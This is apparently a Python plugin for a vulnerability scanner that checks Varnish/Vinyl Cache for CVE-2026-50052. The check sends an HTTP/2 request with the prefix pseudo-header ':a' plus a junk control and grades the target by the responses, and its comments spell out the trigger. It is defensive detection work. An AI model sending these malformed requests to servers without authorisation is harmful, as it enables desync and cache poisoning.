"""Varnish / Vinyl Cache HTTP/2 request-smuggling plugin (CVE-2026-50052)."""
from __future__ import annotations

from ..fingerprint import CVEPlugin, register
from ..h2smuggle import h2_available, send_h2
from ..results import Finding

TITLE = "Vinyl/Varnish HTTP/2 pseudo-header prefix desync"
REFS = [
    "https://calif.io/research/my-cousin-vinyl",
    "https://osv.dev/vulnerability/CVE-2026-50052",
    "https://www.openwall.com/lists/oss-security/2026/07/01/9",
]


def _probe(target, ctx, cfg, baseline):
    name = f"CVE-2026-50052 - {TITLE}"
    if not h2_available():
        return Finding(name, "CVE", "info", "n/a", detail="h2 library unavailable")
    scheme = "https" if target.tls else "http"

    base = send_h2(target,
                   [(":method", "GET"), (":scheme", scheme),
                    (":path", ctx.path), (":authority", target.host_header)],
                   timeout=cfg.hang_timeout, verify=cfg.verify)
    if base.status is None:
        return Finding(name, "CVE", "info", "n/a",
                       detail="target did not complete a clean h2 request; +http2 "
                              "likely disabled (default) - skipped",
                       evidence=base.summary())

    def ok(resp) -> bool:
        return bool(resp.status is not None and not resp.reset
                    and not resp.terminated and not resp.error)

    # Root cause: h2h_addhdr matches with Tstrcmp (strncmp over the *given*
    # length), so ":a" (2-byte prefix of ":authority", 2-byte value to avoid the
    # 0-byte assert crash) is matched as ":authority". Send it as the SOLE
    # authority. A patched build (Tstreq, length-checked) answers PROTOCOL_ERROR.
    pfx = send_h2(target,
                  [(":method", "GET"), (":scheme", scheme),
                   (":path", ctx.path), (":a", "xx")],
                  timeout=cfg.hang_timeout, verify=cfg.verify)
    # Control: a non-prefix junk pseudo-header must be rejected regardless.
    junk = send_h2(target,
                   [(":method", "GET"), (":scheme", scheme), (":path", ctx.path),
                    (":zzq", "xx"), (":authority", target.host_header)],
                   timeout=cfg.hang_timeout, verify=cfg.verify)

    ev = {"baseline": base.summary(), "prefix_:a": pfx.summary(),
          "control_:zzq": junk.summary()}

    if ok(pfx) and not ok(junk):
        return Finding(name, "CVE", "vuln", "confirmed",
                       detail="Varnish prefix-matched pseudo-header ':a' as "
                              "':authority' (accepted; a patched build answers "
                              "PROTOCOL_ERROR) -> HTTP/2 desync / cache poisoning",
                       evidence=ev, exploited=True)
    if ok(pfx) and ok(junk):
        return Finding(name, "CVE", "suspicious", "possible",
                       detail="server accepts unknown pseudo-headers in general "
                              "(':a' and junk both accepted) - not clearly this CVE",
                       evidence=ev)
    return Finding(name, "CVE", "safe", "n/a",
                   detail="':a' rejected (PROTOCOL_ERROR/RST) - patched or not "
                          "vulnerable to the pseudo-header prefix match",
                   evidence=ev)


register(CVEPlugin(
    cve="CVE-2026-50052",
    product="varnish",
    title=TITLE,
    affected="Vinyl Cache < 9.0.1, Varnish < 9.0.3 (requires +http2)",
    references=REFS,
    needs_sticky=True,
    requires_h2=True,
    probe=_probe,
))
